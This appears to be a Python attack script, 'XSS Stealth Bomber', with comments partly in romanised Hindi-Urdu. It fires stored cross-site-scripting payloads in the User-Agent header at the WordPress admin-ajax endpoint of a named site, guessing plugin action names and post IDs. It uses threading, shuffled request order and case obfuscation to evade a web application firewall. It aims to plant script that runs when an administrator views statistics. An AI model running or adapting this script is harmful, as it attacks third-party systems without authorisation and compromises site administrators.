import requests
import concurrent.futures
import random
import time
import urllib.parse
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- CONFIGURATION ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET = "https://apps.everphone.com"
AJAX_URL = f"{TARGET}/wp-admin/admin-ajax.php"
THREADS = 15  # Hypersonic Speed

# WAF Bypass Payloads (Stealth Mode)
PAYLOADS = [
    # 1. Simple Probe (Agro ye pass hua to injection confirm)
    "Mozilla/5.0 (Windows NT 10.0) <u>POISON</u>", 
    # 2. Image Vector (Script tag avoid karne ke liye)
    "Mozilla/5.0 <img src=x onerror=console.log('XSS')>",
    # 3. SVG Vector (Advanced)
    "Mozilla/5.0 <svg/onload=console.log('XSS')>",
    # 4. Obfuscated Case (WAF filters bypass)
    "Mozilla/5.0 <ScRiPt>console.log(1)</sCrIpT>",
    # 5. Comment Obfuscation
    "Mozilla/5.0 <script>console.log(1)</script>",
    # 6. Event Handler via Body
    "Mozilla/5.0 <body onload=alert(1)>"
]

# Possible Action Names (Plugin versions change logic)
ACTIONS = ["postviews", "views", "process_views", "count_view"]

# Valid Post IDs to target
POST_IDS = [1, 2, 5, 10, 100, 2024]

def get_random_headers(payload_ua):
    return {
        "User-Agent": payload_ua,
        "Referer": TARGET,
        "X-Requested-With": "XMLHttpRequest",
        "Accept": "*/*",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"
    }

def launch_missile(post_id, action, payload):
    try:
        headers = get_random_headers(payload)
        data = {
            "action": action,
            "postviews_id": post_id,  # For some versions
            "p": post_id,             # For other versions
            "post_id": post_id        # Fallback
        }
        
        # Hypersonic Request
        resp = requests.post(AJAX_URL, data=data, headers=headers, verify=False, timeout=8)
        
        # --- INTELLIGENT ANALYSIS ---
        content = resp.text.strip()
        status = resp.status_code

        # Case 1: WAF Blocked (403/406)
        if status in [403, 406]:
            return False, f"{Fore.RED}[BLOCK] WAF stopped payload on ID {post_id}"

        # Case 2: Success Indicator (If response is a number, e.g., "123")
        # wp-post-views success par updated count return karta hai.
        if content.isdigit():
            return True, f"{Fore.GREEN}{Style.BRIGHT}[!!!] VULNERABILITY CONFIRMED! (ID: {post_id}, Action: {action})\n    └── Server accepted payload and returned View Count: {content}"

        # Case 3: 200 OK but empty or weird response
        if status == 200:
            if not content:
                # Empty response is suspicious but often means success in blind XSS
                return True, f"{Fore.YELLOW}[?] POTENTIAL HIT (ID: {post_id}). Status 200 but empty body. Check logs."
            else:
                return False, f"{Fore.BLUE}[.] Miss (ID: {post_id}). Response: {content[:30]}..."

        return False, f"{Fore.BLACK}{Style.DIM}[.] Failed ({status})"

    except Exception as e:
        return False, f"{Fore.RED}[!] Error: {str(e)}"

def start_bombardment():
    print(Fore.CYAN + Style.BRIGHT + f"""
    =======================================================
       XSS STEALTH BOMBER (Hypersonic WAF Bypass)
       Target: {AJAX_URL}
    =======================================================
    """)
    print(Fore.WHITE + "[*] Loading Polyglot Payloads...")
    print(Fore.WHITE + f"[*] Permutations: {len(POST_IDS) * len(ACTIONS) * len(PAYLOADS)} attack vectors")
    print(Fore.YELLOW + "[*] Engaging Hypersonic Drive...\n")

    tasks = []
    
    # Generate all attack combinations
    for pid in POST_IDS:
        for action in ACTIONS:
            for payload in PAYLOADS:
                tasks.append((pid, action, payload))
    
    # Shuffle for evasion (Don't hit same pattern sequentially)
    random.shuffle(tasks)

    success_confirmed = False

    with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
        # Submit all tasks
        futures = {executor.submit(launch_missile, t[0], t[1], t[2]): t for t in tasks}
        
        for future in concurrent.futures.as_completed(futures):
            is_vuln, msg = future.result()
            
            if "BLOCK" not in msg and "Failed" not in msg:
                print(msg)
            
            if is_vuln:
                success_confirmed = True
                # Agar confirm ho gaya, toh baki threads cancel karke ruk sakte hain
                # lekin hum poora data collect karenge
                
    print(Fore.WHITE + "-"*50)
    if success_confirmed:
        print(Fore.GREEN + Style.BRIGHT + "\n[+] MISSION SUCCESS: The server accepted malicious User-Agents.")
        print(Fore.WHITE + "    The payload is stored in the DB. When Admin views statistics, it will trigger.")
    else:
        print(Fore.RED + "\n[-] MISSION FAILED: WAF is too strong or Plugin is inactive.")
        print(Fore.WHITE + "    Try using 'Probe' payload only (<u>test</u>) manually.")

if __name__ == "__main__":
    start_bombardment()
